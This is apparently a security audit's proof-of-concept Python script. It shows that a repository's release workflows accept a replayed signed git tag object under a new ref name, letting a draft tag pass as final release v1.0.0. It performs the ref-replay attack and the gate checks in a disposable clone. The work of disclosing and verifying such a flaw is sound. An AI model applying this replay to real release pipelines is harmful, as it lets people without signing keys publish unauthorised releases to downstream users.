#!/usr/bin/env python3
"""PoC (TOOL-01): the release signature gate accepts a *replayed* signed tag object under a new ref name.

`.github/workflows/release.yml` (job `lint`, step "Verify release tag signature...") and
`.github/workflows/deploy-site.yml` (step "Resolve and cryptographically verify immutable release tag")
authenticate a release with `git tag -v -- "${TAG}"`. `git tag -v` verifies the signature over the tag
*object*; it does not compare the `tag <name>` header inside the signed object with the ref name being
verified. Anyone who can push a ref (but does NOT hold the signing key) can therefore point
`refs/tags/v1.0.0` at the existing signed `v1.0.0-draft.18` tag object and every check in the gate passes.

This script reproduces the exact shell logic of the gate inside a throw-away clone of this repository
(using the real signed tag and the real ALLOWED_SIGNERS). Nothing in the working repository is modified.

Run from repo root:  python3 audit-artifacts/draft18-cold-generalist/poc_release_tag_replay.py
"""
import os, re, shutil, subprocess, sys, tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SRC_TAG = "v1.0.0-draft.18"
FORGED = "v1.0.0"          # no '-' => release.yml marks it as a NON-prerelease final release

def git(cwd, *args, check=True):
    return subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, check=check)

if shutil.which("ssh-keygen") is None:
    print("NOT REPRODUCED: ssh-keygen unavailable (needed by git for SSH signature verification)"); sys.exit(1)

tmp = Path(tempfile.mkdtemp(prefix="seallink-tag-replay-"))
try:
    clone = tmp / "clone"
    git(ROOT, "clone", "--quiet", "--no-hardlinks", str(ROOT), str(clone))
    git(clone, "fetch", "--quiet", str(ROOT), f"refs/tags/{SRC_TAG}:refs/tags/{SRC_TAG}", "--force")
    tag_obj = git(clone, "rev-parse", f"refs/tags/{SRC_TAG}").stdout.strip()
    assert git(clone, "cat-file", "-t", tag_obj).stdout.strip() == "tag"

    # --- attacker step: one ref update, no signing key involved --------------------------------
    git(clone, "update-ref", f"refs/tags/{FORGED}", tag_obj)

    # --- the gate, transcribed from release.yml lines 28-43 ------------------------------------
    assert re.fullmatch(r"v[0-9]+\.[0-9]+\.[0-9]+(-[a-z0-9.]+)?", FORGED), "tag-name regex"
    signers = tmp / "ALLOWED_SIGNERS"
    main_commit = git(ROOT, "rev-parse", "4522c4baa63ca309034258e32f49db1fb4e2ef15").stdout.strip()
    signers.write_text(git(clone, "show", f"{main_commit}:ALLOWED_SIGNERS").stdout, encoding="utf-8")
    v = git(clone, "-c", f"gpg.ssh.allowedSignersFile={signers}", "tag", "-v", "--", FORGED, check=False)
    tag_commit = git(clone, "rev-parse", "--verify", f"refs/tags/{FORGED}^{{commit}}").stdout.strip()
    git(clone, "checkout", "--quiet", "--detach", tag_commit)
    head = git(clone, "rev-parse", "HEAD").stdout.strip()

    embedded = [l for l in git(clone, "cat-file", "tag", f"refs/tags/{FORGED}").stdout.splitlines() if l.startswith("tag ")][0][4:]
    prerelease = "-" in FORGED

    print(f"signed tag object      : {tag_obj}")
    print(f"ref being verified     : refs/tags/{FORGED}")
    print(f"name inside signed obj : {embedded}")
    print(f"`git tag -v -- {FORGED}` exit code : {v.returncode}")
    print("  " + (v.stderr.strip().splitlines() or ["<no stderr>"])[0])
    print(f"HEAD == tag commit     : {head == tag_commit}  ({tag_commit[:12]})")
    print(f"release.yml prerelease flag for '{FORGED}': {str(prerelease).lower()}")

    # --- does either workflow compare the embedded name with the ref name? ---------------------
    wf_guard = False
    for wf in ("release.yml", "deploy-site.yml"):
        txt = (ROOT / ".github/workflows" / wf).read_text(encoding="utf-8")
        if re.search(r"cat-file\s+tag|%\(tag\)|verify-tag\s+--format|for-each-ref[^\n]*%\(", txt):
            wf_guard = True
    print(f"workflows bind embedded tag name to ref name: {wf_guard}")

    if v.returncode == 0 and embedded != FORGED and head == tag_commit and not wf_guard:
        print(f"\nCONFIRMED: release gate accepts refs/tags/{FORGED} backed by the signed '{embedded}' tag object; "
              f"a non-signer with tag-push rights can publish draft.18 as final '{FORGED}' (prerelease={str(prerelease).lower()})")
        sys.exit(0)
    print("NOT REPRODUCED"); sys.exit(1)
finally:
    shutil.rmtree(tmp, ignore_errors=True)
